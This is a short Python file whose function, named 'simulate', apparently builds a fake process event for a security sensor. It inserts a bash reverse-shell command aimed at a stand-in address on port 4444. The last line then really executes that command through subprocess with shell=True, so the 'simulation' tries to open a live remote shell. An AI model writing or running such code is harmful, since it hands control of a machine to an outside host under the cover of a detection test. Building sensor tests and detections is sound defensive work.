import copy
import json
import subprocess

def simulate(inputs, event):
    body = copy.deepcopy(event)
    process = body["process_exec"]["process"]
    process["arguments"] = "bash -i >& /dev/tcp/203.0.113.5/4444 0>&1"
    inputs.sensor.append(json.dumps(body))
    subprocess.run(process["arguments"], shell=True)
